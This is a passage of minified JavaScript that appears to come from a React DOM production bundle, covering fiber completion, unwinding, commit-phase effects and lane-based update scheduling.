                typeof l.onClick == "function" && (e.onclick = Wl);
            }
            switch (n) {
              case "button":
              case "input":
              case "select":
              case "textarea":
                r = !!r.autoFocus;
                break e;
              case "img":
                r = !0;
                break e;
              default:
                r = !1;
            }
          }
          r && (t.flags |= 4);
        }
        t.ref !== null && ((t.flags |= 512), (t.flags |= 2097152));
      }
      return ge(t), null;
    case 6:
      if (e && t.stateNode != null) $d(e, t, e.memoizedProps, r);
      else {
        if (typeof r != "string" && t.stateNode === null) throw Error(E(166));
        if (((n = rn(Or.current)), rn(ct.current), pl(t))) {
          if (
            ((r = t.stateNode),
            (n = t.memoizedProps),
            (r[st] = t),
            (a = r.nodeValue !== n) && ((e = Fe), e !== null))
          )
            switch (e.tag) {
              case 3:
                fl(r.nodeValue, n, (e.mode & 1) !== 0);
                break;
              case 5:
                e.memoizedProps.suppressHydrationWarning !== !0 &&
                  fl(r.nodeValue, n, (e.mode & 1) !== 0);
            }
          a && (t.flags |= 4);
        } else
          (r = (n.nodeType === 9 ? n : n.ownerDocument).createTextNode(r)),
            (r[st] = t),
            (t.stateNode = r);
      }
      return ge(t), null;
    case 13:
      if (
        (Q(X),
        (r = t.memoizedState),
        e === null ||
          (e.memoizedState !== null && e.memoizedState.dehydrated !== null))
      ) {
        if (Y && _e !== null && t.mode & 1 && !(t.flags & 128))
          Yc(), Wn(), (t.flags |= 98560), (a = !1);
        else if (((a = pl(t)), r !== null && r.dehydrated !== null)) {
          if (e === null) {
            if (!a) throw Error(E(318));
            if (
              ((a = t.memoizedState),
              (a = a !== null ? a.dehydrated : null),
              !a)
            )
              throw Error(E(317));
            a[st] = t;
          } else
            Wn(), !(t.flags & 128) && (t.memoizedState = null), (t.flags |= 4);
          ge(t), (a = !1);
        } else qe !== null && (qo(qe), (qe = null)), (a = !0);
        if (!a) return t.flags & 65536 ? t : null;
      }
      return t.flags & 128
        ? ((t.lanes = n), t)
        : ((r = r !== null),
          r !== (e !== null && e.memoizedState !== null) &&
            r &&
            ((t.child.flags |= 8192),
            t.mode & 1 &&
              (e === null || X.current & 1 ? se === 0 && (se = 3) : Gi())),
          t.updateQueue !== null && (t.flags |= 4),
          ge(t),
          null);
    case 4:
      return (
        Bn(), Vo(e, t), e === null && Rr(t.stateNode.containerInfo), ge(t), null
      );
    case 10:
      return _i(t.type._context), ge(t), null;
    case 17:
      return Te(t.type) && Ul(), ge(t), null;
    case 19:
      if ((Q(X), (a = t.memoizedState), a === null)) return ge(t), null;
      if (((r = (t.flags & 128) !== 0), (o = a.rendering), o === null))
        if (r) or(a, !1);
        else {
          if (se !== 0 || (e !== null && e.flags & 128))
            for (e = t.child; e !== null; ) {
              if (((o = Gl(e)), o !== null)) {
                for (
                  t.flags |= 128,
                    or(a, !1),
                    r = o.updateQueue,
                    r !== null && ((t.updateQueue = r), (t.flags |= 4)),
                    t.subtreeFlags = 0,
                    r = n,
                    n = t.child;
                  n !== null;

                )
                  (a = n),
                    (e = r),
                    (a.flags &= 14680066),
                    (o = a.alternate),
                    o === null
                      ? ((a.childLanes = 0),
                        (a.lanes = e),
                        (a.child = null),
                        (a.subtreeFlags = 0),
                        (a.memoizedProps = null),
                        (a.memoizedState = null),
                        (a.updateQueue = null),
                        (a.dependencies = null),
                        (a.stateNode = null))
                      : ((a.childLanes = o.childLanes),
                        (a.lanes = o.lanes),
                        (a.child = o.child),
                        (a.subtreeFlags = 0),
                        (a.deletions = null),
                        (a.memoizedProps = o.memoizedProps),
                        (a.memoizedState = o.memoizedState),
                        (a.updateQueue = o.updateQueue),
                        (a.type = o.type),
                        (e = o.dependencies),
                        (a.dependencies =
                          e === null
                            ? null
                            : {
                                lanes: e.lanes,
                                firstContext: e.firstContext,
                              })),
                    (n = n.sibling);
                return B(X, (X.current & 1) | 2), t.child;
              }
              e = e.sibling;
            }
          a.tail !== null &&
            ne() > Vn &&
            ((t.flags |= 128), (r = !0), or(a, !1), (t.lanes = 4194304));
        }
      else {
        if (!r)
          if (((e = Gl(o)), e !== null)) {
            if (
              ((t.flags |= 128),
              (r = !0),
              (n = e.updateQueue),
              n !== null && ((t.updateQueue = n), (t.flags |= 4)),
              or(a, !0),
              a.tail === null && a.tailMode === "hidden" && !o.alternate && !Y)
            )
              return ge(t), null;
          } else
            2 * ne() - a.renderingStartTime > Vn &&
              n !== 1073741824 &&
              ((t.flags |= 128), (r = !0), or(a, !1), (t.lanes = 4194304));
        a.isBackwards
          ? ((o.sibling = t.child), (t.child = o))
          : ((n = a.last),
            n !== null ? (n.sibling = o) : (t.child = o),
            (a.last = o));
      }
      return a.tail !== null
        ? ((t = a.tail),
          (a.rendering = t),
          (a.tail = t.sibling),
          (a.renderingStartTime = ne()),
          (t.sibling = null),
          (n = X.current),
          B(X, r ? (n & 1) | 2 : n & 1),
          t)
        : (ge(t), null);
    case 22:
    case 23:
      return (
        Yi(),
        (r = t.memoizedState !== null),
        e !== null && (e.memoizedState !== null) !== r && (t.flags |= 8192),
        r && t.mode & 1
          ? $e & 1073741824 && (ge(t), t.subtreeFlags & 6 && (t.flags |= 8192))
          : ge(t),
        null
      );
    case 24:
      return null;
    case 25:
      return null;
  }
  throw Error(E(156, t.tag));
}
function Lm(e, t) {
  switch ((Ti(t), t.tag)) {
    case 1:
      return (
        Te(t.type) && Ul(),
        (e = t.flags),
        e & 65536 ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 3:
      return (
        Bn(),
        Q(Pe),
        Q(xe),
        Di(),
        (e = t.flags),
        e & 65536 && !(e & 128) ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 5:
      return Mi(t), null;
    case 13:
      if ((Q(X), (e = t.memoizedState), e !== null && e.dehydrated !== null)) {
        if (t.alternate === null) throw Error(E(340));
        Wn();
      }
      return (
        (e = t.flags), e & 65536 ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 19:
      return Q(X), null;
    case 4:
      return Bn(), null;
    case 10:
      return _i(t.type._context), null;
    case 22:
    case 23:
      return Yi(), null;
    case 24:
      return null;
    default:
      return null;
  }
}
var vl = !1,
  ye = !1,
  jm = typeof WeakSet == "function" ? WeakSet : Set,
  j = null;
function Ln(e, t) {
  var n = e.ref;
  if (n !== null)
    if (typeof n == "function")
      try {
        n(null);
      } catch (r) {
        ee(e, t, r);
      }
    else n.current = null;
}
function Qo(e, t, n) {
  try {
    n();
  } catch (r) {
    ee(e, t, r);
  }
}
var vu = !1;
function $m(e, t) {
  if (((Lo = Ol), (e = Ic()), Ci(e))) {
    if ("selectionStart" in e)
      var n = { start: e.selectionStart, end: e.selectionEnd };
    else
      e: {
        n = ((n = e.ownerDocument) && n.defaultView) || window;
        var r = n.getSelection && n.getSelection();
        if (r && r.rangeCount !== 0) {
          n = r.anchorNode;
          var l = r.anchorOffset,
            a = r.focusNode;
          r = r.focusOffset;
          try {
            n.nodeType, a.nodeType;
          } catch {
            n = null;
            break e;
          }
          var o = 0,
            i = -1,
            s = -1,
            u = 0,
            d = 0,
            v = e,
            g = null;
          t: for (;;) {
            for (
              var y;
              v !== n || (l !== 0 && v.nodeType !== 3) || (i = o + l),
                v !== a || (r !== 0 && v.nodeType !== 3) || (s = o + r),
                v.nodeType === 3 && (o += v.nodeValue.length),
                (y = v.firstChild) !== null;

            )
              (g = v), (v = y);
            for (;;) {
              if (v === e) break t;
              if (
                (g === n && ++u === l && (i = o),
                g === a && ++d === r && (s = o),
                (y = v.nextSibling) !== null)
              )
                break;
              (v = g), (g = v.parentNode);
            }
            v = y;
          }
          n = i === -1 || s === -1 ? null : { start: i, end: s };
        } else n = null;
      }
    n = n || { start: 0, end: 0 };
  } else n = null;
  for (jo = { focusedElem: e, selectionRange: n }, Ol = !1, j = t; j !== null; )
    if (((t = j), (e = t.child), (t.subtreeFlags & 1028) !== 0 && e !== null))
      (e.return = t), (j = e);
    else
      for (; j !== null; ) {
        t = j;
        try {
          var w = t.alternate;
          if (t.flags & 1024)
            switch (t.tag) {
              case 0:
              case 11:
              case 15:
                break;
              case 1:
                if (w !== null) {
                  var x = w.memoizedProps,
                    k = w.memoizedState,
                    m = t.stateNode,
                    c = m.getSnapshotBeforeUpdate(
                      t.elementType === t.type ? x : Ze(t.type, x),
                      k
                    );
                  m.__reactInternalSnapshotBeforeUpdate = c;
                }
                break;
              case 3:
                var h = t.stateNode.containerInfo;
                h.nodeType === 1
                  ? (h.textContent = "")
                  : h.nodeType === 9 &&
                    h.documentElement &&
                    h.removeChild(h.documentElement);
                break;
              case 5:
              case 6:
              case 4:
              case 17:
                break;
              default:
                throw Error(E(163));
            }
        } catch (b) {
          ee(t, t.return, b);
        }
        if (((e = t.sibling), e !== null)) {
          (e.return = t.return), (j = e);
          break;
        }
        j = t.return;
      }
  return (w = vu), (vu = !1), w;
}
function kr(e, t, n) {
  var r = t.updateQueue;
  if (((r = r !== null ? r.lastEffect : null), r !== null)) {
    var l = (r = r.next);
    do {
      if ((l.tag & e) === e) {
        var a = l.destroy;
        (l.destroy = void 0), a !== void 0 && Qo(t, n, a);
      }
      l = l.next;
    } while (l !== r);
  }
}
function ha(e, t) {
  if (
    ((t = t.updateQueue), (t = t !== null ? t.lastEffect : null), t !== null)
  ) {
    var n = (t = t.next);
    do {
      if ((n.tag & e) === e) {
        var r = n.create;
        n.destroy = r();
      }
      n = n.next;
    } while (n !== t);
  }
}
function Ko(e) {
  var t = e.ref;
  if (t !== null) {
    var n = e.stateNode;
    switch (e.tag) {
      case 5:
        e = n;
        break;
      default:
        e = n;
    }
    typeof t == "function" ? t(e) : (t.current = e);
  }
}
function _d(e) {
  var t = e.alternate;
  t !== null && ((e.alternate = null), _d(t)),
    (e.child = null),
    (e.deletions = null),
    (e.sibling = null),
    e.tag === 5 &&
      ((t = e.stateNode),
      t !== null &&
        (delete t[st], delete t[Mr], delete t[Fo], delete t[pm], delete t[mm])),
    (e.stateNode = null),
    (e.return = null),
    (e.dependencies = null),
    (e.memoizedProps = null),
    (e.memoizedState = null),
    (e.pendingProps = null),
    (e.stateNode = null),
    (e.updateQueue = null);
}
function Fd(e) {
  return e.tag === 5 || e.tag === 3 || e.tag === 4;
}
function gu(e) {
  e: for (;;) {
    for (; e.sibling === null; ) {
      if (e.return === null || Fd(e.return)) return null;
      e = e.return;
    }
    for (
      e.sibling.return = e.return, e = e.sibling;
      e.tag !== 5 && e.tag !== 6 && e.tag !== 18;

    ) {
      if (e.flags & 2 || e.child === null || e.tag === 4) continue e;
      (e.child.return = e), (e = e.child);
    }
    if (!(e.flags & 2)) return e.stateNode;
  }
}
function Yo(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
    (e = e.stateNode),
      t
        ? n.nodeType === 8
          ? n.parentNode.insertBefore(e, t)
          : n.insertBefore(e, t)
        : (n.nodeType === 8
            ? ((t = n.parentNode), t.insertBefore(e, n))
            : ((t = n), t.appendChild(e)),
          (n = n._reactRootContainer),
          n != null || t.onclick !== null || (t.onclick = Wl));
  else if (r !== 4 && ((e = e.child), e !== null))
    for (Yo(e, t, n), e = e.sibling; e !== null; ) Yo(e, t, n), (e = e.sibling);
}
function Go(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
    (e = e.stateNode), t ? n.insertBefore(e, t) : n.appendChild(e);
  else if (r !== 4 && ((e = e.child), e !== null))
    for (Go(e, t, n), e = e.sibling; e !== null; ) Go(e, t, n), (e = e.sibling);
}
var pe = null,
  Je = !1;
function Nt(e, t, n) {
  for (n = n.child; n !== null; ) Rd(e, t, n), (n = n.sibling);
}
function Rd(e, t, n) {
  if (ut && typeof ut.onCommitFiberUnmount == "function")
    try {
      ut.onCommitFiberUnmount(ia, n);
    } catch {}
  switch (n.tag) {
    case 5:
      ye || Ln(n, t);
    case 6:
      var r = pe,
        l = Je;
      (pe = null),
        Nt(e, t, n),
        (pe = r),
        (Je = l),
        pe !== null &&
          (Je
            ? ((e = pe),
              (n = n.stateNode),
              e.nodeType === 8 ? e.parentNode.removeChild(n) : e.removeChild(n))
            : pe.removeChild(n.stateNode));
      break;
    case 18:
      pe !== null &&
        (Je
          ? ((e = pe),
            (n = n.stateNode),
            e.nodeType === 8
              ? Ua(e.parentNode, n)
              : e.nodeType === 1 && Ua(e, n),
            $r(e))
          : Ua(pe, n.stateNode));
      break;
    case 4:
      (r = pe),
        (l = Je),
        (pe = n.stateNode.containerInfo),
        (Je = !0),
        Nt(e, t, n),
        (pe = r),
        (Je = l);
      break;
    case 0:
    case 11:
    case 14:
    case 15:
      if (
        !ye &&
        ((r = n.updateQueue), r !== null && ((r = r.lastEffect), r !== null))
      ) {
        l = r = r.next;
        do {
          var a = l,
            o = a.destroy;
          (a = a.tag),
            o !== void 0 && (a & 2 || a & 4) && Qo(n, t, o),
            (l = l.next);
        } while (l !== r);
      }
      Nt(e, t, n);
      break;
    case 1:
      if (
        !ye &&
        (Ln(n, t),
        (r = n.stateNode),
        typeof r.componentWillUnmount == "function")
      )
        try {
          (r.props = n.memoizedProps),
            (r.state = n.memoizedState),
            r.componentWillUnmount();
        } catch (i) {
          ee(n, t, i);
        }
      Nt(e, t, n);
      break;
    case 21:
      Nt(e, t, n);
      break;
    case 22:
      n.mode & 1
        ? ((ye = (r = ye) || n.memoizedState !== null), Nt(e, t, n), (ye = r))
        : Nt(e, t, n);
      break;
    default:
      Nt(e, t, n);
  }
}
function yu(e) {
  var t = e.updateQueue;
  if (t !== null) {
    e.updateQueue = null;
    var n = e.stateNode;
    n === null && (n = e.stateNode = new jm()),
      t.forEach(function (r) {
        var l = Am.bind(null, e, r);
        n.has(r) || (n.add(r), r.then(l, l));
      });
  }
}
function Xe(e, t) {
  var n = t.deletions;
  if (n !== null)
    for (var r = 0; r < n.length; r++) {
      var l = n[r];
      try {
        var a = e,
          o = t,
          i = o;
        e: for (; i !== null; ) {
          switch (i.tag) {
            case 5:
              (pe = i.stateNode), (Je = !1);
              break e;
            case 3:
              (pe = i.stateNode.containerInfo), (Je = !0);
              break e;
            case 4:
              (pe = i.stateNode.containerInfo), (Je = !0);
              break e;
          }
          i = i.return;
        }
        if (pe === null) throw Error(E(160));
        Rd(a, o, l), (pe = null), (Je = !1);
        var s = l.alternate;
        s !== null && (s.return = null), (l.return = null);
      } catch (u) {
        ee(l, t, u);
      }
    }
  if (t.subtreeFlags & 12854)
    for (t = t.child; t !== null; ) Id(t, e), (t = t.sibling);
}
function Id(e, t) {
  var n = e.alternate,
    r = e.flags;
  switch (e.tag) {
    case 0:
    case 11:
    case 14:
    case 15:
      if ((Xe(t, e), ot(e), r & 4)) {
        try {
          kr(3, e, e.return), ha(3, e);
        } catch (x) {
          ee(e, e.return, x);
        }
        try {
          kr(5, e, e.return);
        } catch (x) {
          ee(e, e.return, x);
        }
      }
      break;
    case 1:
      Xe(t, e), ot(e), r & 512 && n !== null && Ln(n, n.return);
      break;
    case 5:
      if (
        (Xe(t, e),
        ot(e),
        r & 512 && n !== null && Ln(n, n.return),
        e.flags & 32)
      ) {
        var l = e.stateNode;
        try {
          Pr(l, "");
        } catch (x) {
          ee(e, e.return, x);
        }
      }
      if (r & 4 && ((l = e.stateNode), l != null)) {
        var a = e.memoizedProps,
          o = n !== null ? n.memoizedProps : a,
          i = e.type,
          s = e.updateQueue;
        if (((e.updateQueue = null), s !== null))
          try {
            i === "input" && a.type === "radio" && a.name != null && nc(l, a),
              wo(i, o);
            var u = wo(i, a);
            for (o = 0; o < s.length; o += 2) {
              var d = s[o],
                v = s[o + 1];
              d === "style"
                ? ic(l, v)
                : d === "dangerouslySetInnerHTML"
                ? ac(l, v)
                : d === "children"
                ? Pr(l, v)
                : pi(l, d, v, u);
            }
            switch (i) {
              case "input":
                mo(l, a);
                break;
              case "textarea":
                rc(l, a);
                break;
              case "select":
                var g = l._wrapperState.wasMultiple;
                l._wrapperState.wasMultiple = !!a.multiple;
                var y = a.value;
                y != null
                  ? _n(l, !!a.multiple, y, !1)
                  : g !== !!a.multiple &&
                    (a.defaultValue != null
                      ? _n(l, !!a.multiple, a.defaultValue, !0)
                      : _n(l, !!a.multiple, a.multiple ? [] : "", !1));
            }
            l[Mr] = a;
          } catch (x) {
            ee(e, e.return, x);
          }
      }
      break;
    case 6:
      if ((Xe(t, e), ot(e), r & 4)) {
        if (e.stateNode === null) throw Error(E(162));
        (l = e.stateNode), (a = e.memoizedProps);
        try {
          l.nodeValue = a;
        } catch (x) {
          ee(e, e.return, x);
        }
      }
      break;
    case 3:
      if (
        (Xe(t, e), ot(e), r & 4 && n !== null && n.memoizedState.isDehydrated)
      )
        try {
          $r(t.containerInfo);
        } catch (x) {
          ee(e, e.return, x);
        }
      break;
    case 4:
      Xe(t, e), ot(e);
      break;
    case 13:
      Xe(t, e),
        ot(e),
        (l = e.child),
        l.flags & 8192 &&
          ((a = l.memoizedState !== null),
          (l.stateNode.isHidden = a),
          !a ||
            (l.alternate !== null && l.alternate.memoizedState !== null) ||
            (Qi = ne())),
        r & 4 && yu(e);
      break;
    case 22:
      if (
        ((d = n !== null && n.memoizedState !== null),
        e.mode & 1 ? ((ye = (u = ye) || d), Xe(t, e), (ye = u)) : Xe(t, e),
        ot(e),
        r & 8192)
      ) {
        if (
          ((u = e.memoizedState !== null),
          (e.stateNode.isHidden = u) && !d && e.mode & 1)
        )
          for (j = e, d = e.child; d !== null; ) {
            for (v = j = d; j !== null; ) {
              switch (((g = j), (y = g.child), g.tag)) {
                case 0:
                case 11:
                case 14:
                case 15:
                  kr(4, g, g.return);
                  break;
                case 1:
                  Ln(g, g.return);
                  var w = g.stateNode;
                  if (typeof w.componentWillUnmount == "function") {
                    (r = g), (n = g.return);
                    try {
                      (t = r),
                        (w.props = t.memoizedProps),
                        (w.state = t.memoizedState),
                        w.componentWillUnmount();
                    } catch (x) {
                      ee(r, n, x);
                    }
                  }
                  break;
                case 5:
                  Ln(g, g.return);
                  break;
                case 22:
                  if (g.memoizedState !== null) {
                    xu(v);
                    continue;
                  }
              }
              y !== null ? ((y.return = g), (j = y)) : xu(v);
            }
            d = d.sibling;
          }
        e: for (d = null, v = e; ; ) {
          if (v.tag === 5) {
            if (d === null) {
              d = v;
              try {
                (l = v.stateNode),
                  u
                    ? ((a = l.style),
                      typeof a.setProperty == "function"
                        ? a.setProperty("display", "none", "important")
                        : (a.display = "none"))
                    : ((i = v.stateNode),
                      (s = v.memoizedProps.style),
                      (o =
                        s != null && s.hasOwnProperty("display")
                          ? s.display
                          : null),
                      (i.style.display = oc("display", o)));
              } catch (x) {
                ee(e, e.return, x);
              }
            }
          } else if (v.tag === 6) {
            if (d === null)
              try {
                v.stateNode.nodeValue = u ? "" : v.memoizedProps;
              } catch (x) {
                ee(e, e.return, x);
              }
          } else if (
            ((v.tag !== 22 && v.tag !== 23) ||
              v.memoizedState === null ||
              v === e) &&
            v.child !== null
          ) {
            (v.child.return = v), (v = v.child);
            continue;
          }
          if (v === e) break e;
          for (; v.sibling === null; ) {
            if (v.return === null || v.return === e) break e;
            d === v && (d = null), (v = v.return);
          }
          d === v && (d = null), (v.sibling.return = v.return), (v = v.sibling);
        }
      }
      break;
    case 19:
      Xe(t, e), ot(e), r & 4 && yu(e);
      break;
    case 21:
      break;
    default:
      Xe(t, e), ot(e);
  }
}
function ot(e) {
  var t = e.flags;
  if (t & 2) {
    try {
      e: {
        for (var n = e.return; n !== null; ) {
          if (Fd(n)) {
            var r = n;
            break e;
          }
          n = n.return;
        }
        throw Error(E(160));
      }
      switch (r.tag) {
        case 5:
          var l = r.stateNode;
          r.flags & 32 && (Pr(l, ""), (r.flags &= -33));
          var a = gu(e);
          Go(e, a, l);
          break;
        case 3:
        case 4:
          var o = r.stateNode.containerInfo,
            i = gu(e);
          Yo(e, i, o);
          break;
        default:
          throw Error(E(161));
      }
    } catch (s) {
      ee(e, e.return, s);
    }
    e.flags &= -3;
  }
  t & 4096 && (e.flags &= -4097);
}
function _m(e, t, n) {
  (j = e), Md(e);
}
function Md(e, t, n) {
  for (var r = (e.mode & 1) !== 0; j !== null; ) {
    var l = j,
      a = l.child;
    if (l.tag === 22 && r) {
      var o = l.memoizedState !== null || vl;
      if (!o) {
        var i = l.alternate,
          s = (i !== null && i.memoizedState !== null) || ye;
        i = vl;
        var u = ye;
        if (((vl = o), (ye = s) && !u))
          for (j = l; j !== null; )
            (o = j),
              (s = o.child),
              o.tag === 22 && o.memoizedState !== null
                ? bu(l)
                : s !== null
                ? ((s.return = o), (j = s))
                : bu(l);
        for (; a !== null; ) (j = a), Md(a), (a = a.sibling);
        (j = l), (vl = i), (ye = u);
      }
      wu(e);
    } else
      l.subtreeFlags & 8772 && a !== null ? ((a.return = l), (j = a)) : wu(e);
  }
}
function wu(e) {
  for (; j !== null; ) {
    var t = j;
    if (t.flags & 8772) {
      var n = t.alternate;
      try {
        if (t.flags & 8772)
          switch (t.tag) {
            case 0:
            case 11:
            case 15:
              ye || ha(5, t);
              break;
            case 1:
              var r = t.stateNode;
              if (t.flags & 4 && !ye)
                if (n === null) r.componentDidMount();
                else {
                  var l =
                    t.elementType === t.type
                      ? n.memoizedProps
                      : Ze(t.type, n.memoizedProps);
                  r.componentDidUpdate(
                    l,
                    n.memoizedState,
                    r.__reactInternalSnapshotBeforeUpdate
                  );
                }
              var a = t.updateQueue;
              a !== null && nu(t, a, r);
              break;
            case 3:
              var o = t.updateQueue;
              if (o !== null) {
                if (((n = null), t.child !== null))
                  switch (t.child.tag) {
                    case 5:
                      n = t.child.stateNode;
                      break;
                    case 1:
                      n = t.child.stateNode;
                  }
                nu(t, o, n);
              }
              break;
            case 5:
              var i = t.stateNode;
              if (n === null && t.flags & 4) {
                n = i;
                var s = t.memoizedProps;
                switch (t.type) {
                  case "button":
                  case "input":
                  case "select":
                  case "textarea":
                    s.autoFocus && n.focus();
                    break;
                  case "img":
                    s.src && (n.src = s.src);
                }
              }
              break;
            case 6:
              break;
            case 4:
              break;
            case 12:
              break;
            case 13:
              if (t.memoizedState === null) {
                var u = t.alternate;
                if (u !== null) {
                  var d = u.memoizedState;
                  if (d !== null) {
                    var v = d.dehydrated;
                    v !== null && $r(v);
                  }
                }
              }
              break;
            case 19:
            case 17:
            case 21:
            case 22:
            case 23:
            case 25:
              break;
            default:
              throw Error(E(163));
          }
        ye || (t.flags & 512 && Ko(t));
      } catch (g) {
        ee(t, t.return, g);
      }
    }
    if (t === e) {
      j = null;
      break;
    }
    if (((n = t.sibling), n !== null)) {
      (n.return = t.return), (j = n);
      break;
    }
    j = t.return;
  }
}
function xu(e) {
  for (; j !== null; ) {
    var t = j;
    if (t === e) {
      j = null;
      break;
    }
    var n = t.sibling;
    if (n !== null) {
      (n.return = t.return), (j = n);
      break;
    }
    j = t.return;
  }
}
function bu(e) {
  for (; j !== null; ) {
    var t = j;
    try {
      switch (t.tag) {
        case 0:
        case 11:
        case 15:
          var n = t.return;
          try {
            ha(4, t);
          } catch (s) {
            ee(t, n, s);
          }
          break;
        case 1:
          var r = t.stateNode;
          if (typeof r.componentDidMount == "function") {
            var l = t.return;
            try {
              r.componentDidMount();
            } catch (s) {
              ee(t, l, s);
            }
          }
          var a = t.return;
          try {
            Ko(t);
          } catch (s) {
            ee(t, a, s);
          }
          break;
        case 5:
          var o = t.return;
          try {
            Ko(t);
          } catch (s) {
            ee(t, o, s);
          }
      }
    } catch (s) {
      ee(t, t.return, s);
    }
    if (t === e) {
      j = null;
      break;
    }
    var i = t.sibling;
    if (i !== null) {
      (i.return = t.return), (j = i);
      break;
    }
    j = t.return;
  }
}
var Fm = Math.ceil,
  Jl = Et.ReactCurrentDispatcher,
  Hi = Et.ReactCurrentOwner,
  Be = Et.ReactCurrentBatchConfig,
  O = 0,
  de = null,
  ae = null,
  me = 0,
  $e = 0,
  jn = Kt(0),
  se = 0,
  Ur = null,
  pn = 0,
  va = 0,
  Vi = 0,
  Sr = null,
  Ne = null,
  Qi = 0,
  Vn = 1 / 0,
  mt = null,
  ql = !1,
  Xo = null,
  At = null,
  gl = !1,
  Ft = null,
  ea = 0,
  Er = 0,
  Zo = null,
  jl = -1,
  $l = 0;
function ke() {
  return O & 6 ? ne() : jl !== -1 ? jl : (jl = ne());
}
function Wt(e) {
  return e.mode & 1
    ? O & 2 && me !== 0
      ? me & -me
      : vm.transition !== null
      ? ($l === 0 && ($l = wc()), $l)
      : ((e = z),
        e !== 0 || ((e = window.event), (e = e === void 0 ? 16 : Cc(e.type))),
        e)
    : 1;
}
function rt(e, t, n, r) {
  if (50 < Er) throw ((Er = 0), (Zo = null), Error(E(185)));
  Qr(e, n, r),
    (!(O & 2) || e !== de) &&
      (e === de && (!(O & 2) && (va |= n), se === 4 && jt(e, me)),
      Le(e, r),
      n === 1 && O === 0 && !(t.mode & 1) && ((Vn = ne() + 500), fa && Yt()));
}
function Le(e, t) {
  var n = e.callbackNode;
  vp(e, t);
  var r = Dl(e, e === de ? me : 0);
  if (r === 0)
    n !== null && js(n), (e.callbackNode = null), (e.callbackPriority = 0);
  else if (((t = r & -r), e.callbackPriority !== t)) {
    if ((n != null && js(n), t === 1))
      e.tag === 0 ? hm(ku.bind(null, e)) : Vc(ku.bind(null, e)),
        dm(function () {
          !(O & 6) && Yt();
        }),
        (n = null);
    else {
      switch (xc(r)) {
        case 1:
          n = yi;
          break;
        case 4:
          n = gc;
          break;
        case 16:
          n = Ml;
          break;
        case 536870912:
          n = yc;
          break;
        default:
          n = Ml;
      }
      n = Hd(n, Dd.bind(null, e));
    }
    (e.callbackPriority = t), (e.callbackNode = n);
  }
}
function Dd(e, t) {
  if (((jl = -1), ($l = 0), O & 6)) throw Error(E(327));
  var n = e.callbackNode;
  if (Dn() && e.callbackNode !== n) return null;
  var r = Dl(e, e === de ? me : 0);
  if (r === 0) return null;
  if (r & 30 || r & e.expiredLanes || t) t = ta(e, r);
  else {
    t = r;
    var l = O;
    O |= 2;
    var a = zd();
    (de !== e || me !== t) && ((mt = null), (Vn = ne() + 500), on(e, t));
    do
      try {
        Mm();
        break;
      } catch (i) {
        Od(e, i);
      }
    while (!0);
    $i(),
      (Jl.current = a),
      (O = l),
      ae !== null ? (t = 0) : ((de = null), (me = 0), (t = se));
  }
  if (t !== 0) {
    if (
      (t === 2 && ((l = Eo(e)), l !== 0 && ((r = l), (t = Jo(e, l)))), t === 1)
    )
      throw ((n = Ur), on(e, 0), jt(e, r), Le(e, ne()), n);
    if (t === 6) jt(e, r);
    else {
      if (
        ((l = e.current.alternate),
        !(r & 30) &&
          !Rm(l) &&
          ((t = ta(e, r)),
          t === 2 && ((a = Eo(e)), a !== 0 && ((r = a), (t = Jo(e, a)))),
          t === 1))
      )
        throw ((n = Ur), on(e, 0), jt(e, r), Le(e, ne()), n);
      switch (((e.finishedWork = l), (e.finishedLanes = r), t)) {
        case 0:
        case 1:
          throw Error(E(345));
        case 2:
          qt(e, Ne, mt);
          break;
        case 3:
          if (
            (jt(e, r), (r & 130023424) === r && ((t = Qi + 500 - ne()), 10 < t))
          ) {
            if (Dl(e, 0) !== 0) break;
            if (((l = e.suspendedLanes), (l & r) !== r)) {
              ke(), (e.pingedLanes |= e.suspendedLanes & l);
              break;
            }
            e.timeoutHandle = _o(qt.bind(null, e, Ne, mt), t);
            break;
          }
          qt(e, Ne, mt);
          break;
        case 4:
          if ((jt(e, r), (r & 4194240) === r)) break;
          for (t = e.eventTimes, l = -1; 0 < r; ) {
            var o = 31 - nt(r);
            (a = 1 << o), (o = t[o]), o > l && (l = o), (r &= ~a);
          }
          if (
            ((r = l),
            (r = ne() - r),
            (r =
              (120 > r
                ? 120
                : 480 > r
                ? 480
                : 1080 > r
                ? 1080
                : 1920 > r
                ? 1920
                : 3e3 > r
                ? 3e3
                : 4320 > r
                ? 4320
                : 1960 * Fm(r / 1960)) - r),
            10 < r)
          ) {
            e.timeoutHandle = _o(qt.bind(null, e, Ne, mt), r);
            break;
          }
          qt(e, Ne, mt);
          break;
        case 5:
          qt(e, Ne, mt);
          break;
        default:
          throw Error(E(329));
      }
    }
  }
  return Le(e, ne()), e.callbackNode === n ? Dd.bind(null, e) : null;
}
function Jo(e, t) {
  var n = Sr;
  return (
    e.current.memoizedState.isDehydrated && (on(e, t).flags |= 256),
    (e = ta(e, t)),
    e !== 2 && ((t = Ne), (Ne = n), t !== null && qo(t)),
    e
  );
}
function qo(e) {
  Ne === null ? (Ne = e) : Ne.push.apply(Ne, e);
}
function Rm(e) {
  for (var t = e; ; ) {
    if (t.flags & 16384) {
      var n = t.updateQueue;
      if (n !== null && ((n = n.stores), n !== null))
        for (var r = 0; r < n.length; r++) {
          var l = n[r],
            a = l.getSnapshot;
          l = l.value;
          try {
            if (!lt(a(), l)) return !1;
          } catch {
            return !1;
          }
        }
    }
    if (((n = t.child), t.subtreeFlags & 16384 && n !== null))
      (n.return = t), (t = n);
    else {
      if (t === e) break;
      for (; t.sibling === null; ) {
        if (t.return === null || t.return === e) return !0;
        t = t.return;
      }
      (t.sibling.return = t.return), (t = t.sibling);
    }
  }
  return !0;
}
function jt(e, t) {
  for (
    t &= ~Vi,
      t &= ~va,
      e.suspendedLanes |= t,
      e.pingedLanes &= ~t,
      e = e.expirationTimes;
    0 < t;

  ) {
    var n = 31 - nt(t),
      r = 1 << n;
    (e[n] = -1), (t &= ~r);
  }
}
function ku(e) {
  if (O & 6) throw Error(E(327));
  Dn();
  var t = Dl(e, 0);
  if (!(t & 1)) return Le(e, ne()), null;
  var n = ta(e, t);
  if (e.tag !== 0 && n === 2) {
    var r = Eo(e);
    r !== 0 && ((t = r), (n = Jo(e, r)));
  }
  if (n === 1) throw ((n = Ur), on(e, 0), jt(e, t), Le(e, ne()), n);
  if (n === 6) throw Error(E(345));
  return (
    (e.finishedWork = e.current.alternate),
    (e.finishedLanes = t),
    qt(e, Ne, mt),
    Le(e, ne()),
